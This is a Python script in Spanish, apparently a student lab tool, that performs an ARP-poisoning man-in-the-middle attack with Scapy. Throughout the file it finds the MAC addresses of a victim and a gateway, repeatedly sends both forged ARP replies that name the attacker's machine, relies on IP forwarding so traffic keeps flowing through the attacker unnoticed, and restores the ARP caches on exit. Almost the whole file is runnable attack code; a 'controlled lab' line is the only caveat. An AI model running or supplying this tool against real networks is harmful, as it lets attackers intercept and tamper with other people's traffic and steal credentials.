#!/usr/bin/env python3
"""
=============================================================
  ARP MitM (Man in the Middle) Attack Script
  Protocolo: ARP - Layer 2/3
  Herramienta: Scapy
  Autor: Reymond Marte - 2025-0684
  Uso educativo / laboratorio controlado
=============================================================

DESCRIPCIÓN:
  Realiza un ataque de envenenamiento ARP (ARP Poisoning)
  para posicionarse como intermediario entre la víctima
  y el gateway. Todo el tráfico de la víctima pasa por
  el atacante antes de llegar al destino (MitM).

  Flujo del ataque:
  - Le dice a la VÍCTIMA  : "Yo soy el Gateway"
  - Le dice al GATEWAY    : "Yo soy la Víctima"
  - El atacante reenvía el tráfico para que no se note

REQUISITOS:
  - Python 3.x
  - Scapy: pip install scapy
  - IP Forwarding activo en el atacante
  - Ejecutar como root

ACTIVAR IP FORWARDING (obligatorio antes de ejecutar):
  sudo sysctl -w net.ipv4.ip_forward=1

USO:
  sudo python3 arp_mitm.py -i <interfaz> -v <ip_victima> -g <ip_gateway>

EJEMPLOS:
  sudo python3 arp_mitm.py -i ens3 -v 192.6.84.21 -g 192.6.84.1
  sudo python3 arp_mitm.py -i ens3 -v 192.6.84.21 -g 192.6.84.1 -d 1

PARÁMETROS:
  -i  Interfaz de red (ej: ens3)
  -v  IP de la víctima
  -g  IP del gateway
  -d  Delay entre paquetes ARP (default: 2 segundos)
"""

import argparse
import sys
import time
import signal
from scapy.all import (
    Ether, ARP, sendp, srp, get_if_hwaddr, conf
)


# ──────────────────────────────────────────────
#  Variables globales
# ──────────────────────────────────────────────
sent_count  = 0
start_time  = None
iface_global       = None
victim_ip   = None
gateway_ip  = None
victim_mac  = None
gateway_mac = None


# ──────────────────────────────────────────────
#  Obtener MAC de una IP
# ──────────────────────────────────────────────
def get_mac(ip, iface):
    """Envía un ARP request y retorna la MAC del host."""
    print(f"[*] Obteniendo MAC de {ip}...")
    arp_request = Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=ip)
    result = srp(arp_request, iface=iface, timeout=3, verbose=False)

    if result[0]:
        mac = result[0][0][1].hwsrc
        print(f"[+] {ip} -> {mac}")
        return mac
    else:
        print(f"[!] No se pudo obtener la MAC de {ip}")
        print(f"[!] Verifica que el host esté activo.")
        sys.exit(1)


# ──────────────────────────────────────────────
#  Enviar ARP falso
# ──────────────────────────────────────────────
def poison_arp(target_ip, target_mac, spoof_ip, iface):
    """
    Envenena la caché ARP del target.
    Le dice al target que la IP spoof_ip tiene la MAC del atacante.
    """
    attacker_mac = get_if_hwaddr(iface)
    packet = Ether(dst=target_mac) / ARP(
        op=2,           # ARP Reply
        pdst=target_ip,
        hwdst=target_mac,
        psrc=spoof_ip,
        hwsrc=attacker_mac
    )
    sendp(packet, iface=iface, verbose=False)


# ──────────────────────────────────────────────
#  Restaurar ARP real (contramedida al salir)
# ──────────────────────────────────────────────
def restore_arp(target_ip, target_mac, real_ip, real_mac, iface):
    """Restaura la caché ARP correcta en el target."""
    packet = Ether(dst=target_mac) / ARP(
        op=2,
        pdst=target_ip,
        hwdst=target_mac,
        psrc=real_ip,
        hwsrc=real_mac
    )
    # Enviar varias veces para asegurar restauración
    sendp(packet, iface=iface, count=5, verbose=False)


# ──────────────────────────────────────────────
#  Manejo de interrupción Ctrl+C
# ──────────────────────────────────────────────
def signal_handler(sig, frame):
    elapsed = time.time() - start_time
    print(f"\n\n[!] Ataque interrumpido. Restaurando ARP...")

    restore_arp(victim_ip,  victim_mac,  gateway_ip, gateway_mac, iface_global)
    restore_arp(gateway_ip, gateway_mac, victim_ip,  victim_mac,  iface_global)

    print(f"[✓] Tablas ARP restauradas correctamente.")
    print(f"[*] Paquetes enviados    : {sent_count}")
    print(f"[*] Tiempo transcurrido  : {elapsed:.2f}s")
    sys.exit(0)


# ──────────────────────────────────────────────
#  Ataque principal
# ──────────────────────────────────────────────
def arp_mitm(iface, v_ip, g_ip, delay):
    global sent_count, start_time
    global iface_global, victim_ip, gateway_ip
    global victim_mac, gateway_mac

    iface_global = iface
    victim_ip    = v_ip
    gateway_ip   = g_ip

    print("=" * 60)
    print("  ARP MitM Attack - Herramienta de Laboratorio")
    print("=" * 60)
    print(f"  Interfaz  : {iface}")
    print(f"  Víctima   : {v_ip}")
    print(f"  Gateway   : {g_ip}")
    print(f"  Delay     : {delay}s")
    print("=" * 60)

    # Verificar IP forwarding
    try:
        with open("/proc/sys/net/ipv4/ip_forward") as f:
            forwarding = f.read().strip()
        if forwarding != "1":
            print("\n[!] ADVERTENCIA: IP Forwarding está desactivado.")
            print("[!] El tráfico de la víctima NO será reenviado.")
            print("[!] Actívalo con: sudo sysctl -w net.ipv4.ip_forward=1\n")
        else:
            print("\n[✓] IP Forwarding activo — tráfico será reenviado.\n")
    except:
        pass

    # Obtener MACs reales
    victim_mac  = get_mac(v_ip, iface)
    gateway_mac = get_mac(g_ip, iface)
    attacker_mac = get_if_hwaddr(iface)

    print(f"\n[*] Atacante MAC : {attacker_mac}")
    print(f"[*] Iniciando envenenamiento ARP... Ctrl+C para detener.\n")

    conf.verb = 0
    start_time = time.time()
    signal.signal(signal.SIGINT, signal_handler)

    print(f"{'Ciclo':<8} {'Acción':<45} {'Estado'}")
    print("-" * 65)

    cycle = 1
    while True:
        # Envenenar víctima: "El gateway soy yo"
        poison_arp(v_ip, victim_mac, g_ip, iface)
        sent_count += 1

        # Envenenar gateway: "La víctima soy yo"
        poison_arp(g_ip, gateway_mac, v_ip, iface)
        sent_count += 1

        print(f"{cycle:<8} "
              f"Víctima cree que GW={g_ip} es {attacker_mac[:17]}   "
              f"[✓]")
        print(f"{'':8} "
              f"GW cree que Víctima={v_ip} es {attacker_mac[:17]} "
              f"[✓]")
        print()

        cycle += 1
        time.sleep(delay)


# ──────────────────────────────────────────────
#  Punto de entrada
# ──────────────────────────────────────────────
def main():
    parser = argparse.ArgumentParser(
        description="ARP MitM Attack Script - Uso en laboratorio controlado",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Ejemplos:
  sudo python3 arp_mitm.py -i ens3 -v 192.6.84.21 -g 192.6.84.1
  sudo python3 arp_mitm.py -i ens3 -v 192.6.84.21 -g 192.6.84.1 -d 1
        """
    )
    parser.add_argument("-i", "--iface",   required=True, help="Interfaz de red (ej: ens3)")
    parser.add_argument("-v", "--victim",  required=True, help="IP de la víctima")
    parser.add_argument("-g", "--gateway", required=True, help="IP del gateway")
    parser.add_argument("-d", "--delay",   type=float, default=2, help="Delay entre envenenamientos en segundos (default: 2)")

    args = parser.parse_args()

    import os
    if os.geteuid() != 0:
        print("[!] Este script requiere privilegios de root.")
        print("    Ejecuta: sudo python3 arp_mitm.py ...")
        sys.exit(1)

    arp_mitm(args.iface, args.victim, args.gateway, args.delay)


if __name__ == "__main__":
    main()
